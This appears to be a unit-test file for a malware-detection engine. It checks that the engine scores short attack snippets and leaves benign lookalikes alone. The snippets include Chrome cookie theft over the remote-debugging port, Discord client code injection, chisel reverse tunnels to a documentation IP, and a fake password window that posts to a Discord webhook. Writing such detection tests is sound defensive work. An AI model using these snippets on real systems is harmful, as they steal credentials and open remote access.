# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Tricks on browsers, chat programs and people. Short, incomplete texts with made-up addresses that are only rated, never run; '~~' splits
telling words so that no antivirus takes this file for what it describes."""
import unittest

from tests import _env  # noqa: F401
import engine as E

P = lambda s: s.replace('~~', '')
COOKIES, DISCORD = 'copies browser cookies or game logins', 'puts code into Discord'
EXT = 'loads an extension into the browser out of a folder that any program can write to'
TUNNEL, ASKS = 'opens a tunnel into this PC for a computer on the internet', 'asks for a password and sends it away'
UD = 'Google\\Chrome\\User Da~~ta'
WINDOW = 'import tkinter as tk,requests\nr=tk.Tk();r.title("%s")\ne=tk.Entry(r,show="*");e.pack()\ndef go():\n    requests.post("%s",json={"content":e.get()})\ntk.Button(r,text="OK",command=go).pack();r.mainloop()'
HOOK = 'https://disc~~ord.com/api/web~~hooks/1/a'
FOUND = {
    'cookies, ps1': (COOKIES, 45, 'ps1', 'Start-Process chrome.exe "--remote-debug~~ging-port=9222 --user-data-dir=$env:LOCALAPPDATA\\' + UD + '"\n$q=\'{"id":1,"method":"Network.getAll~~Cookies"}\'\n$ws.SendAsync($q)'),
    'cookies, js': (COOKIES, 45, 'js', 'const {spawn}=require("child_~~process");spawn(chrome,["--remote-debug~~ging-port=9222","--user-data-dir="+process.env.LOCALAPPDATA+"\\\\Google\\\\Chrome\\\\User Da~~ta"]);\nws.send(JSON.stringify({id:1,method:"Network.getAll~~Cookies"}));'),
    'extension, bat': (EXT, 25, 'bat', 'start chrome.exe --load-ext~~ension="%APPDATA%\\ext"'),
    'extension, ps1': (EXT, 25, 'ps1', 'Start-Process msedge.exe "--load-ext~~ension=$env:LOCALAPPDATA\\ext"'),
    'discord, py': (DISCORD, 25, 'py', 'import os,requests\nfor r,_,f in os.walk(os.getenv("LOCALAPPDATA")+"\\\\Discord"):\n    if "discord_desktop_~~core" in r and "index.js" in f:\n        open(r+"\\\\index.js","w").write(code)'),
    'tunnel': (TUNNEL, 25, 'bat', 'chis~~el.exe client 203.0.113.7:8080 R:socks'),
    'tunnel to one port': (TUNNEL, 25, 'ps1', '.\\chis~~el.exe client --auth a:b 203.0.113.7:8080 R:4455:127.0.0.1:445'),
    'password window to a chat': (ASKS, 45, 'py', WINDOW % ('Update', HOOK)),
    'password window of Windows': (ASKS, 45, 'py', WINDOW % ('Windows Security', 'https://a.example.invalid/x')),
}
FINE = {
    'a browser of its own for tests': (COOKIES, 'js', 'const p=spawn(chrome,["--remote-debugging-port=9222","--user-data-dir="+os.tmpdir()+"/profile"]);\nawait client.send("Network.getAllCookies");'),
    'an extension of a programmer': (EXT, 'bat', 'chrome.exe --load-extension=C:\\src\\my-extension --user-data-dir=C:\\src\\profile'),
    'looks at Discord': (DISCORD, 'py', 'import os\nfor r,_,f in os.walk(d):\n    if "discord_desktop_~~core" in r:\n        print(open(r+"\\\\index.js").read())'),
    'a tunnel out': (TUNNEL, 'bat', 'chis~~el.exe client tunnel.example.org 8080:localhost:80'),
    'a sign-in window of a program': (ASKS, 'py', WINDOW % ('My shop', 'https://shop.example.org/login')),
}


def reasons(ext, text):
    r = E.new_result('')
    E.analyze_blob(r, 'x.' + ext, P(text).encode(), E.new_ctx(), 0)
    E.finalize(r)
    return {x[1]: x[0] for x in r['reasons']}


class Tricks(unittest.TestCase):
    def test_found(self):
        for k, (why, points, ext, text) in FOUND.items():
            with self.subTest(k):
                self.assertEqual(reasons(ext, text).get(why), points)

    def test_ordinary_use(self):
        for k, (why, ext, text) in FINE.items():
            with self.subTest(k):
                self.assertNotIn(why, reasons(ext, text))


if __name__ == '__main__':
    unittest.main()
